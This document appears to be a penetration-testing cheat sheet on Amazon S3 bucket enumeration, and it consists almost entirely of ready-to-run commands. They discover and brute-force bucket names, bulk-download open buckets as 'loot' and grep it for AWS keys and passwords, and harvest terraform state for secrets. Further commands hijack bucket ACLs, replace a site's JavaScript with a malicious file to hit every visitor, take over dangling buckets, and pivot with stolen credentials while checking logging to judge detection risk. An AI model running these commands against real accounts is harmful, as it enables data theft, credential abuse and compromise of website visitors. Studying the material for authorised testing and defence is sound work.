---
title: "S3 Bucket Enumeration Cheat Sheet: AWS Access and Permissions"
description: >-
  Amazon S3 enumeration commands for bucket discovery, object listings, anonymous access, ACLs, policies, writable storage and AWS identity checks.
icon: bucket
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# S3 Bucket Enumeration

## S3 Bucket Enumeration — Cheat Sheet

{% hint style="info" %}
**What is S3 Bucket Enumeration?**

S3 enumeration examines bucket existence, region, object listings, and access configuration. Listing permission and object-read permission are separate; a denied listing does not establish whether known object keys are readable.
{% endhint %}

<details open>

<summary>Bucket Discovery &amp; Naming Recon</summary>

{% code title="Region-specific buckets resolve as &lt;bucket&gt;.s3.&lt;region&gt;.amazonaws.com" overflow="wrap" %}
```bash
# Resolve a name to confirm it's an S3 bucket / endpoint
nslookup <bucket>.s3.amazonaws.com
dig +short <bucket>.s3.amazonaws.com
# NXDOMAIN = no such bucket; CNAME to s3-*.amazonaws.com = exists
```
{% endcode %}

{% code title="Use the disclosed region for the s3.&lt;region&gt;.amazonaws.com endpoint" overflow="wrap" %}
```bash
# Region disclosure via 301 + x-amz-bucket-region header
curl -sI https://<bucket>.s3.amazonaws.com/ | grep -i 'x-amz-bucket-region'
# 301 PermanentRedirect leaks the bucket's home region
```
{% endcode %}

{% code title="Static assets are often served from a CDN-fronted public bucket" overflow="wrap" %}
```bash
# Mine bucket names from page source, JS, and assets
curl -s https://target.com | grep -oE '[a-z0-9.-]+\.s3[.-][a-z0-9-]*\.amazonaws\.com'
curl -s https://target.com | grep -oE 's3://[a-z0-9.-]+'
```
{% endcode %}

{% code title="CNAMEs like assets.target.com -&gt; bucket.s3.amazonaws.com are common" overflow="wrap" %}
```bash
# Certificate Transparency can surface bucket-backed hostnames
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sort -u | grep -i s3
```
{% endcode %}

{% code title="Bucket names are global — reuse known patterns across all of AWS" overflow="wrap" %}
```text
# Common naming patterns to feed a brute list
<company>
<company>-backup   <company>-backups
<company>-prod     <company>-dev    <company>-staging
<company>-assets   <company>-static <company>-media
<company>-logs     <company>-data   <company>-uploads
<company>-private  <company>-public <company>-config
<company>-terraform <company>-tfstate <company>-cf-templates
```
{% endcode %}

{% code title="Purely passive recon — no requests reach the target&#x27;s infrastructure" overflow="wrap" %}
```bash
# GrayhatWarfare: search 300M+ already-indexed public objects
# https://buckets.grayhatwarfare.com/  (web UI + API)
curl -s "https://buckets.grayhatwarfare.com/api/v2/buckets/?keywords=<company>&access-token=<KEY>"
```
{% endcode %}

{% code title="Also try s3.&lt;region&gt;.amazonaws.com and the dualstack/website endpoints" overflow="wrap" %}
```text
# Google/Bing dorks for indexed bucket listings
site:s3.amazonaws.com <company>
site:s3.amazonaws.com inurl:<keyword>
site:amazonaws.com intitle:"index of" <company>
"<company>" site:s3-external-1.amazonaws.com
```
{% endcode %}

</details>

<details open>

<summary>Listing Bucket Contents</summary>

{% code title="Reading the XML Error code distinguishes denied vs nonexistent buckets" overflow="wrap" %}
```bash
# Anonymous listing — XML if ListBucket is public
curl -s https://<bucket>.s3.amazonaws.com/
# <ListBucketResult> with <Key> elements = readable & listable
# <Error><Code>AccessDenied</Code> = exists, listing denied
# <Code>NoSuchBucket</Code> = does not exist
```
{% endcode %}

{% code title="--recursive walks every prefix; pipe to wc -l to gauge object count" overflow="wrap" %}
```bash
# AWS CLI without credentials
aws s3 ls s3://<bucket> --no-sign-request
aws s3 ls s3://<bucket> --no-sign-request --recursive --human-readable
```
{% endcode %}

{% code title="Free-tier creds from a throwaway AWS account defeat AuthenticatedUsers ACLs" overflow="wrap" %}
```bash
# Authenticated listing with your own creds
aws s3 ls s3://<bucket> --recursive
aws s3 ls s3://<bucket> --region <region>
# AllUsers vs AuthenticatedUsers: a bucket may deny anon but allow ANY AWS account
```
{% endcode %}

{% code title="delimiter=/ returns CommonPrefixes, letting you walk the folder tree" overflow="wrap" %}
```bash
# Paginate listing past the 1000-key cap via the REST API
curl -s "https://<bucket>.s3.amazonaws.com/?list-type=2&max-keys=1000"
curl -s "https://<bucket>.s3.amazonaws.com/?list-type=2&continuation-token=<TOKEN>"
curl -s "https://<bucket>.s3.amazonaws.com/?prefix=backups/&delimiter=/"
```
{% endcode %}

{% code title="GetObjectVersion with ?versionId=&lt;id&gt; retrieves a specific historical object" overflow="wrap" %}
```bash
# Enumerate object versions (often left readable even when current is restricted)
aws s3api list-object-versions --bucket <bucket> --no-sign-request
curl -s "https://<bucket>.s3.amazonaws.com/?versions"
```
{% endcode %}

{% code title="Handles pagination and parallel transfers better than looping curl" overflow="wrap" %}
```text
# rclone for fast recursive listing & sync of an open bucket
rclone lsf :s3:<bucket> --s3-provider AWS --s3-no-check-bucket --s3-env-auth=false
rclone copy :s3:<bucket> ./loot --transfers 16
```
{% endcode %}

</details>

<details open>

<summary>Bucket Name Brute Force</summary>

{% code title="-enumerate dumps object listings for buckets it finds readable" overflow="wrap" %}
```text
# s3scanner: check a list of names for existence + open perms
s3scanner -bucket-file names.txt -enumerate
s3scanner scan -bucket <bucket>   # single bucket, reports ACL state
```
{% endcode %}

{% code title="Built-in mutation list covers dev/prod/backup/static-style suffixes" overflow="wrap" %}
```text
# cloud_enum: AWS/Azure/GCP bucket+service brute from a keyword
cloud_enum -k <company> -k <product> --disable-azure --disable-gcp -l ce.log
```
{% endcode %}

{% code title="403 still means the bucket exists — worth retrying authenticated" overflow="wrap" %}
```bash
# ffuf: brute the bucket name in the Host-style URL, filter by status
ffuf -w names.txt -u https://FUZZ.s3.amazonaws.com/ -mc 200,403 -fc 404 -o ffuf-s3.json
# 200 = listable, 403 = exists (denied), 404 = no such bucket
```
{% endcode %}

{% code title="Mutation tools (cloud_enum, lazys3) automate this permutation step" overflow="wrap" %}
```bash
# Permute a wordlist with environments/affixes before brute
for n in $(cat base.txt); do for s in '' -prod -dev -staging -backup -assets -logs; do echo "$n$s"; echo "$n$s-$RANDOM" ; done; done | sort -u > names.txt
```
{% endcode %}

{% code title="bucket_finder also reports buckets that exist but deny listing" overflow="wrap" %}
```bash
# lazys3 / bucket_finder classic Ruby brute helpers
ruby lazys3.rb <company>
ruby bucket_finder.rb names.txt --download
```
{% endcode %}

{% code title="us-east-1 uses the bare s3.amazonaws.com host with no region label" overflow="wrap" %}
```text
# Rate-limit awareness: distribute across regional endpoints
https://<name>.s3.amazonaws.com/
https://<name>.s3.us-west-2.amazonaws.com/
https://<name>.s3.eu-west-1.amazonaws.com/
```
{% endcode %}

</details>

<details open>

<summary>ACL &amp; Bucket Policy Checks</summary>

{% code title="READ_ACP grant lets you read the ACL even when object read is denied" overflow="wrap" %}
```bash
# Read the bucket ACL (grantees)
aws s3api get-bucket-acl --bucket <bucket> --no-sign-request
aws s3api get-bucket-acl --bucket <bucket>   # authenticated
# Look for URI .../groups/global/AllUsers or .../AuthenticatedUsers
```
{% endcode %}

{% code title="Enumerate per-object ACLs when bucket listing is allowed but downloads 403" overflow="wrap" %}
```bash
# Read the object-level ACL for a specific key
aws s3api get-object-acl --bucket <bucket> --key path/to/file --no-sign-request
```
{% endcode %}

{% code title="Policies can grant write/delete to * even when ACLs look locked down" overflow="wrap" %}
```bash
# Dump the bucket policy JSON (if GetBucketPolicy is allowed)
aws s3api get-bucket-policy --bucket <bucket> --output text | jq .
# Hunt for Principal:"*", broad Action s3:*, and missing Condition blocks
```
{% endcode %}

{% code title="If absent or all false, ACL/policy misconfigs actually take effect" overflow="wrap" %}
```bash
# Check Public Access Block — the master kill-switch
aws s3api get-public-access-block --bucket <bucket>
# All four flags true = bucket can't be made public regardless of ACL/policy
```
{% endcode %}

{% code title="WRITE_ACP is critical: it lets you rewrite the ACL and seize control" overflow="wrap" %}
```bash
# Probe each permission individually
aws s3api get-bucket-acl --bucket <b> --no-sign-request   # READ_ACP
aws s3 ls s3://<b> --no-sign-request                      # READ (list)
aws s3 cp ./poc.txt s3://<b>/poc.txt --no-sign-request    # WRITE
aws s3api put-bucket-acl --bucket <b> --acl public-read --no-sign-request  # WRITE_ACP
```
{% endcode %}

{% code title="Misconfigured accounts often block ACLs but forget policy controls" overflow="wrap" %}
```bash
# Block-public-access bypass mindset: ACLs ignored != policy ignored
# IgnorePublicAcls only neutralizes ACLs; a public *bucket policy* still
# applies unless BlockPublicPolicy/RestrictPublicBuckets are also set.
aws s3api get-bucket-policy-status --bucket <bucket>
```
{% endcode %}

</details>

<details open>

<summary>Reading Public Objects &amp; Loot</summary>

{% code title="Predictable names (db.sql, .env, backup.zip, config.json) are prime targets" overflow="wrap" %}
```bash
# Direct object fetch (no listing needed if you know the key)
curl -s https://<bucket>.s3.amazonaws.com/path/to/secret.env -o secret.env
aws s3 cp s3://<bucket>/backup.sql ./ --no-sign-request
```
{% endcode %}

{% code title="sync resumes and skips already-downloaded files on re-runs" overflow="wrap" %}
```bash
# Bulk-pull everything from an open bucket
aws s3 sync s3://<bucket> ./loot --no-sign-request
aws s3 cp s3://<bucket> ./loot --recursive --no-sign-request
```
{% endcode %}

{% code title="AKIA-prefixed access keys can be tested with aws sts get-caller-identity" overflow="wrap" %}
```bash
# High-value object keys to grep for after download
grep -rIl -E 'AKIA[0-9A-Z]{16}|aws_secret_access_key|BEGIN.*PRIVATE KEY|password|api[_-]?key' ./loot
```
{% endcode %}

{% code title="Search keys for tfstate, .tfvars, cloudformation, parameters.json" overflow="wrap" %}
```bash
# Terraform state & CloudFormation = infra + secrets goldmine
aws s3 cp s3://<bucket>/terraform.tfstate ./ --no-sign-request
# tfstate stores resource attributes incl. plaintext secrets, RDS passwords
```
{% endcode %}

{% code title="Deleted current objects leave a delete-marker but versions persist" overflow="wrap" %}
```bash
# Snapshot recovery via object versions
aws s3api list-object-versions --bucket <bucket> --prefix config/ --no-sign-request
aws s3api get-object --bucket <bucket> --key config/.env --version-id <ID> out.env --no-sign-request
```
{% endcode %}

{% code title="Website endpoints are HTTP-only and ignore the XML REST listing" overflow="wrap" %}
```bash
# Inspect the S3 static-website endpoint separately
curl -s http://<bucket>.s3-website-<region>.amazonaws.com/
curl -sI http://<bucket>.s3-website.<region>.amazonaws.com/
```
{% endcode %}

</details>

<details open>

<summary>Writable Buckets &amp; S3 Takeover</summary>

{% code title="Use a benign, timestamped PoC file and remove it after confirming" overflow="wrap" %}
```bash
# Confirm anonymous write (high severity)
echo 'pentest-poc' > poc.txt
aws s3 cp poc.txt s3://<bucket>/poc-$(date +%s).txt --no-sign-request
curl -s https://<bucket>.s3.amazonaws.com/poc-*.txt   # verify it stuck
```
{% endcode %}

{% code title="Check Cache-Control/CDN TTL — CloudFront may cache the old file" overflow="wrap" %}
```bash
# Overwrite assets served by a site backed by the bucket
aws s3 cp evil.js s3://<bucket>/static/app.js --no-sign-request --content-type application/javascript
# If site loads app.js, this is stored XSS / supply-chain on every visitor
```
{% endcode %}

{% code title="Get your canonical ID via: aws s3api list-buckets --query Owner.ID" overflow="wrap" %}
```bash
# Hijack the ACL when WRITE_ACP is open
aws s3api put-bucket-acl --bucket <bucket> --grant-full-control id=<your-canonical-id> --no-sign-request
aws s3api put-object-acl --bucket <bucket> --key file --acl public-read --no-sign-request
```
{% endcode %}

{% code title="Region matters: you must recreate the bucket in the original region" overflow="wrap" %}
```bash
# Detect a dangling S3 CNAME (takeover precondition)
dig +short CNAME assets.target.com
# -> <bucket>.s3.amazonaws.com  but bucket returns NoSuchBucket = claimable
curl -s https://assets.target.com | grep -i 'NoSuchBucket'
```
{% endcode %}

{% code title="us-east-1 omits LocationConstraint; report and release the name after PoC" overflow="wrap" %}
```bash
# Claim the dangling bucket to complete takeover (authorized scope only)
aws s3api create-bucket --bucket <missing-bucket> --region <region> \
  --create-bucket-configuration LocationConstraint=<region>
aws s3 website s3://<missing-bucket> --index-document index.html
aws s3 cp proof.html s3://<missing-bucket>/index.html --acl public-read
```
{% endcode %}

{% code title="Always confirm region + NoSuchBucket before attempting to claim" overflow="wrap" %}
```text
# Automated takeover screening across many hosts
nuclei -l live-hosts.txt -t http/takeovers/aws-bucket-takeover.yaml
# plus the manual NoSuchBucket grep above for confirmation
```
{% endcode %}

</details>

<details open>

<summary>Post-Access AWS Enumeration</summary>

{% code title="get-caller-identity works with almost any valid policy — safe first call" overflow="wrap" %}
```bash
# Validate any AWS keys you looted
export AWS_ACCESS_KEY_ID=AKIA...; export AWS_SECRET_ACCESS_KEY=...
aws sts get-caller-identity   # who am I + account ID
aws s3 ls                     # buckets this principal can see
```
{% endcode %}

{% code title="simulate-principal-policy avoids noisy trial-and-error API calls" overflow="wrap" %}
```bash
# Map S3-related permissions of the current principal
aws iam get-user 2>/dev/null
aws iam list-attached-user-policies --user-name <user>
aws iam simulate-principal-policy --policy-source-arn <arn> --action-names s3:PutBucketPolicy s3:GetObject s3:PutObject
```
{% endcode %}

{% code title="Owner canonical ID differs from the 12-digit account number" overflow="wrap" %}
```bash
# Cross-account/owner discovery on an open bucket
aws s3api list-buckets --query 'Owner.ID' --output text
aws s3api get-bucket-acl --bucket <bucket> --query 'Owner'
```
{% endcode %}

{% code title="S3 data-event logging in CloudTrail is off by default in many accounts" overflow="wrap" %}
```bash
# Check logging/observability to assess detection risk
aws s3api get-bucket-logging --bucket <bucket>
aws cloudtrail describe-trails 2>/dev/null
aws s3api get-bucket-notification-configuration --bucket <bucket>
```
{% endcode %}

{% code title="Lambda env vars and Secrets Manager often store DB and API creds" overflow="wrap" %}
```bash
# Pivot: enumerate other services with valid creds
aws s3 ls                       # storage
aws ec2 describe-instances       # compute
aws secretsmanager list-secrets  # secrets
aws lambda list-functions        # code + env vars
```
{% endcode %}

{% code title="head-bucket returns 200/403/404 without listing object contents" overflow="wrap" %}
```bash
# Bucket region/endpoint sanity for scoped, non-destructive testing
aws s3api get-bucket-location --bucket <bucket> --no-sign-request
aws s3api head-bucket --bucket <bucket> --no-sign-request
```
{% endcode %}

</details>
